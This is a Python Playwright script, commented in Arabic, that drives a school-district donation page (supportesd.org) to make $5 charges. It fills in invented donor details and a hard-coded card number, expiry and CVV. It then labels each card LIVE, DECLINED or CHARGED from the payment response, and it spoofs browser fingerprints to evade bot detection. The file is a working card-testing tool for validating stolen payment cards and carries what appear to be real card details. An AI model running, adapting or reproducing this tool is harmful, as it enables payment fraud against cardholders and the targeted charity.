import json
import random
import re
import sys
from playwright.sync_api import sync_playwright

sys.stdout.reconfigure(line_buffering=True)

BASE = "https://supportesd.org"
CAMPAIGN_ID = "esdallas-TEF-campaign"
USER_AGENT = "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36"


def safe_fill(page, selectors, value, label=""):
    """يحاول يملأ input بأي من الـ selectors"""
    for sel in selectors:
        try:
            loc = page.locator(sel).first
            if loc.count() > 0:
                loc.fill(value, timeout=5000)
                if label:
                    print(f"  [+] {label}: filled")
                return True
        except Exception:
            continue
    if label:
        print(f"  [!] {label}: not found")
    return False


def safe_click(page, selectors, label=""):
    """يحاول يدوس على أي من الـ selectors"""
    for sel in selectors:
        try:
            loc = page.locator(sel).first
            if loc.count() > 0 and loc.is_visible():
                loc.click(timeout=5000)
                if label:
                    print(f"  [+] {label}: clicked")
                return True
        except Exception:
            continue
    if label:
        print(f"  [!] {label}: not found")
    return False


def check_card(card, playwright):
    browser = playwright.chromium.launch(
        headless=True,
        args=["--no-sandbox", "--disable-dev-shm-usage", "--disable-blink-features=AutomationControlled"],
    )
    context = browser.new_context(
        user_agent=USER_AGENT,
        viewport={"width": 390, "height": 844},
        locale="en-US",
    )
    context.add_init_script("""
        Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
        window.chrome = {runtime: {}};
    """)
    page = context.new_page()

    # ─── Capture GraphQL responses ───
    graphql_responses = []

    def on_response(resp):
        if "graph_ql" in resp.url:
            try:
                body = resp.text()
                if "createPayment" in body or "saveCheckoutSession" in body:
                    graphql_responses.append(body)
                    if "createPayment" in body:
                        print(f"  [📥] createPayment response captured: {body[:200]}")
            except Exception:
                pass

    page.on("response", on_response)

    result = {"status": "ERROR", "message": "No response captured"}

    try:
        # ═══ STEP 1: افتح صفحة الهبوط ═══
        print("[Step 1] Opening landing page...")
        page.goto(f"{BASE}/campaigns/{CAMPAIGN_ID}/give/step-1", wait_until="networkidle", timeout=60000)
        page.wait_for_timeout(3000)

        # دوس Give Today
        safe_click(page, [
            'a:has-text("Give Today")',
            'button:has-text("Give Today")',
            'a:has-text("Give Now")',
            'button:has-text("Give Now")',
        ], "Give Today")
        page.wait_for_timeout(3000)
        print(f"  [+] Now at: {page.url}")

        # ═══ STEP 2: اختيار المبلغ ═══
        print("\n[Step 2] Selecting amount $5...")
        page.wait_for_timeout(2000)

        # جرب يدوس على $5
        if not safe_click(page, [
            'button:has-text("$5")',
            'label:has-text("$5")',
            '[data-amount="5"]',
            'text="$5"',
        ], "Amount $5"):
            # لو مش موجود، اكتب 5 في الـ custom
            safe_fill(page, [
                'input[name*="amount" i]',
                'input[placeholder*="amount" i]',
                'input[type="number"]',
            ], "5", "Custom amount")

        page.wait_for_timeout(1500)

        # دوس Continue to Contact Info
        safe_click(page, [
            'button:has-text("CONTINUE TO CONTACT INFO")',
            'button:has-text("Continue to Contact")',
            'button:has-text("Continue")',
        ], "Continue to Contact Info")
        page.wait_for_timeout(3000)
        print(f"  [+] Now at: {page.url}")

        # ═══ STEP 3: Contact Info ═══
        print("\n[Step 3] Filling contact info...")
        page.wait_for_timeout(2000)

        email = f"wafa{random.randint(1000, 9999)}@gmail.com"

        # الاسم الأول
        safe_fill(page, [
            'input[name*="firstName" i]',
            'input[placeholder*="First" i]',
            'input[aria-label*="First" i]',
        ], "Wafa", "First name")

        # الاسم الأخير
        safe_fill(page, [
            'input[name*="lastName" i]',
            'input[placeholder*="Last" i]',
            'input[aria-label*="Last" i]',
        ], "Bro", "Last name")

        # الإيميل
        safe_fill(page, [
            'input[type="email"]',
            'input[name*="email" i]',
            'input[placeholder*="Email" i]',
        ], email, "Email")

        # الهاتف
        safe_fill(page, [
            'input[type="tel"]',
            'input[name*="phone" i]',
            'input[placeholder*="Phone" i]',
        ], "2016856773", "Phone")

        # العنوان
        safe_fill(page, [
            'input[name*="address" i]',
            'input[placeholder*="Address" i]',
        ], "W35", "Address")

        # Zip
        safe_fill(page, [
            'input[name*="zip" i]',
            'input[name*="postal" i]',
            'input[placeholder*="Zip" i]',
        ], "90011", "Zip code")

        # City
        safe_fill(page, [
            'input[name*="city" i]',
            'input[placeholder*="City" i]',
        ], "Los Angeles", "City")

        # State
        try:
            state_sel = page.locator('select[name*="state" i]').first
            if state_sel.count() > 0:
                state_sel.select_option("CA", timeout=5000)
                print("  [+] State: CA")
        except Exception as e:
            print(f"  [!] State: {e}")

        # Country
        try:
            country_sel = page.locator('select[name*="country" i]').first
            if country_sel.count() > 0:
                country_sel.select_option("US", timeout=5000)
                print("  [+] Country: US")
        except Exception:
            pass

        page.wait_for_timeout(2000)

        # ─── Affiliation: Parent + Class Year 2038 ───
        print("\n  [Affiliation]")
        try:
            # جرب يدوس على Parent
            safe_click(page, [
                'button:has-text("Parent")',
                'label:has-text("Parent")',
                'text="Parent"',
            ], "Parent")

            # Class year
            safe_fill(page, [
                'input[name*="classYear" i]',
                'input[name*="class_year" i]',
                'input[placeholder*="Class" i]',
            ], "2038", "Class year 2038")
        except Exception as e:
            print(f"  [!] Affiliation: {e}")

        # ─── Gift Designation: Athletics ───
        print("\n  [Gift Designation]")
        try:
            # جرب select
            gd_sel = page.locator('select[name*="designation" i], select[name*="giftDesignation" i]').first
            if gd_sel.count() > 0:
                gd_sel.select_option(label="Athletics", timeout=5000)
                print("  [+] Gift Designation: Athletics")
            else:
                # جرب يدوس على Athletics
                safe_click(page, [
                    'button:has-text("Athletics")',
                    'label:has-text("Athletics")',
                ], "Athletics")
        except Exception as e:
            print(f"  [!] Gift Designation: {e}")

        page.wait_for_timeout(2000)

        # دوس Continue to Payment
        safe_click(page, [
            'button:has-text("CONTINUE TO PAYMENT")',
            'button:has-text("Continue to Payment")',
            'button:has-text("Continue")',
        ], "Continue to Payment")
        page.wait_for_timeout(4000)
        print(f"  [+] Now at: {page.url}")

        # ═══ STEP 4: Payment ═══
        print("\n[Step 4] Filling payment...")
        page.wait_for_timeout(2000)

        # ─── اختار Credit or debit card (لو مش مختار) ───
        print("  [Payment Method]")
        safe_click(page, [
            'button:has-text("Credit or debit card")',
            'label:has-text("Credit or debit card")',
            'text="Credit or debit card"',
        ], "Credit or debit card")

        # لو PayPal مختار، غير لـ Card
        try:
            # شوف لو فيه عنصر "Credit or debit card" في النص
            card_opt = page.locator('text="Credit or debit card"').first
            if card_opt.count() > 0:
                card_opt.click(timeout=3000)
                page.wait_for_timeout(1500)
                print("  [+] Selected Credit or debit card")
        except:
            pass

        page.wait_for_timeout(2000)

        # ─── Name on card ───
        safe_fill(page, [
            'input[name*="cardholder" i]',
            'input[name*="nameOnCard" i]',
            'input[name*="name_on_card" i]',
            'input[placeholder*="Name on card" i]',
        ], "Wafa Bro", "Name on card")

        page.wait_for_timeout(3000)

        # ─── Card details via Stripe iframes ───
        print("  [Card details]")
        exp = f"{card['month']}{card['year'][-2:]}"

        # ابحث عن الـ iframes بتاعة Stripe
        stripe_frames = []
        for frame in page.frames:
            url = frame.url.lower()
            if "js.stripe.com" in url and "controller" not in url and "metrics" not in url and "payment-request" not in url:
                try:
                    inputs = frame.query_selector_all("input")
                    if inputs:
                        stripe_frames.append(frame)
                        print(f"  [+] Found Stripe card frame: {frame.name or frame.url[:80]} ({len(inputs)} inputs)")
                except:
                    pass

        if not stripe_frames:
            # جرب كل الـ frames اللي فيها input
            for frame in page.frames:
                try:
                    inputs = frame.query_selector_all("input")
                    if inputs and "stripe" in frame.url.lower():
                        stripe_frames.append(frame)
                except:
                    pass

        # املأ الكارت
        try:
            # Card number - الـ frame الأول
            card_number_filled = False
            exp_filled = False
            cvc_filled = False

            for frame in stripe_frames:
                try:
                    # cardNumber
                    if not card_number_filled:
                        for sel in ['#cardNumber', 'input[name="cardnumber"]', 'input[autocomplete="cc-number"]', 'input']:
                            try:
                                inp = frame.locator(sel).first
                                if inp.count() > 0:
                                    inp.fill(card["number"], timeout=5000)
                                    print(f"  [+] Card number filled")
                                    card_number_filled = True
                                    break
                            except:
                                continue
                    # expiration
                    if not exp_filled and not card_number_filled:
                        for sel in ['#expirationDate', 'input[name="exp-date"]', 'input[autocomplete="cc-exp"]', 'input']:
                            try:
                                inp = frame.locator(sel).first
                                if inp.count() > 0:
                                    inp.fill(exp, timeout=5000)
                                    print(f"  [+] Expiration filled")
                                    exp_filled = True
                                    break
                            except:
                                continue
                    # cvc
                    if not cvc_filled and not card_number_filled:
                        for sel in ['#cvv', 'input[name="cvc"]', 'input[autocomplete="cc-csc"]', 'input']:
                            try:
                                inp = frame.locator(sel).first
                                if inp.count() > 0:
                                    inp.fill(card["cvv"], timeout=5000)
                                    print(f"  [+] CVC filled")
                                    cvc_filled = True
                                    break
                            except:
                                continue
                except:
                    continue

            print(f"  [+] Card fill summary: number={card_number_filled}, exp={exp_filled}, cvc={cvc_filled}")
        except Exception as e:
            print(f"  [!] Card fill error: {e}")

        page.wait_for_timeout(2000)

        # ─── DONATE NOW ───
        print("\n[Step 5] Clicking DONATE NOW...")
        safe_click(page, [
            'button:has-text("DONATE NOW")',
            'button:has-text("Donate Now")',
            'button:has-text("Donate")',
            'button[type="submit"]',
        ], "DONATE NOW")

        # ─── استنى GraphQL response ───
        print("[Step 6] Waiting for GraphQL response...")
        page.wait_for_timeout(25000)

        if graphql_responses:
            print(f"\n[+] Captured {len(graphql_responses)} GraphQL responses")
            for i, resp in enumerate(graphql_responses):
                print(f"\n--- Response {i+1} ---")
                print(resp[:1000])

            # صنف من createPayment response
            for resp in reversed(graphql_responses):
                if "createPayment" in resp:
                    resp_low = resp.lower()
                    if "insufficient" in resp_low:
                        result = {"status": "LIVE", "message": resp[:300]}
                    elif "declined" in resp_low or "try_again_later" in resp_low or "card_declined" in resp_low:
                        result = {"status": "DECLINED", "message": resp[:300]}
                    elif "paymentid" in resp_low or "webconfirmationpath" in resp_low:
                        result = {"status": "CHARGED", "message": resp[:300]}
                    else:
                        result = {"status": "DECLINED", "message": resp[:300]}
                    break
        else:
            print("[!] No GraphQL response captured")
            result = {"status": "ERROR", "message": "No GraphQL response"}

    except Exception as e:
        result = {"status": "ERROR", "message": f"Exception: {str(e)[:300]}"}
    finally:
        browser.close()

    return result


def main():
    cards = [
        {"number": "5143773319207386", "month": "03", "year": "2028", "cvv": "287"},
    ]

    with sync_playwright() as playwright:
        for card in cards:
            print(f"\n{'='*60}")
            print(f"[*] Checking: {card['number'][:6]}...{card['number'][-4:]}")
            print(f"{'='*60}")
            result = check_card(card, playwright)
            print(f"\n[+] FINAL: {result}")
            if result["status"] == "CHARGED":
                break


if __name__ == "__main__":
    main()
